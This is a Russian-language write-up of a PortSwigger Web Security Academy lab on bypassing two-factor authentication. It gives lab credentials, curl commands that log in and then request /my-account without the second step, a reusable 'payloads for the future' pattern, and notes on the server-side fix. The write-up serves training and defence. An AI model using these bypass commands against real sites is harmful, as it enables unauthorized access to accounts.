# Authentication — 2FA Simple Bypass

**Platform:** PortSwigger WSA | **Category:** Web / Authentication | **Difficulty:** Apprentice | **Date:** 2026-05-16 | **Status:** ✅

---

## Target
- **Host:** `0a8f00d30489a2948180fc9200be00d3.web-security-academy.net`
- **Уязвимость:** Обход двухфакторной аутентификации — сессия считается авторизованной после первого шага

---

## Суть

После ввода корректного username/password сервер выдаёт сессионную куку и редиректит на `/login2` (ввод 2FA-кода). Но сессия уже частично аутентифицирована — сервер не проверяет, прошёл ли пользователь второй шаг, если напрямую запросить `/my-account`.

---

## Разведка

- `POST /login` с `carlos:montoya` → 302 redirect на `/login2`
- Сессионная кука уже установлена после первого шага
- `/my-account` доступен без прохождения `/login2`

### Интересные эндпоинты
| Endpoint | Method | Описание |
|----------|--------|----------|
| `/login` | POST | Первый шаг аутентификации |
| `/login2` | GET/POST | Страница 2FA-кода (bypass) |
| `/my-account` | GET | Целевая страница |

---

## Эксплуатация

### Шаги
1. POST на `/login` с `username=carlos&password=montoya` → получаем сессионную куку
2. Напрямую GET `/my-account` минуя `/login2` → сервер пускает без 2FA

### Итоговые пейлоады
```bash
LAB="https://<lab>.web-security-academy.net"

# Шаг 1: первый логин
CSRF=$(curl -s -c /tmp/c.txt "$LAB/login" | grep -oP '(?<=name="csrf" value=")[^"]+')
curl -s -c /tmp/c.txt -b /tmp/c.txt -X POST "$LAB/login" \
  -d "username=carlos&password=montoya&csrf=$CSRF" -o /dev/null

# Шаг 2: bypass 2FA
curl -s -b /tmp/c.txt "$LAB/my-account"
```

---

## Лут

| Что | Значение |
|-----|----------|
| Bypass | Прямой GET `/my-account` после первого шага логина |
| Аккаунт | `carlos:montoya` |

---

## Вывод

- Если сессия создаётся после первого шага — второй шаг нужно принудительно проверять на сервере
- Обход: пропустить `/login2` и напрямую обратиться к защищённому эндпоинту
- Правильная реализация: сессия должна считаться авторизованной только после прохождения всех шагов MFA

---

## Пейлоады на будущее

```bash
# Паттерн bypass 2FA: логин на step1, затем прямой запрос к /my-account или /dashboard
curl -s -X POST /login -d "username=X&password=Y&csrf=T" -c cookies.txt
curl -s -b cookies.txt /my-account   # если пускает — bypass есть
```

---

## References
- https://portswigger.net/web-security/authentication/multi-factor
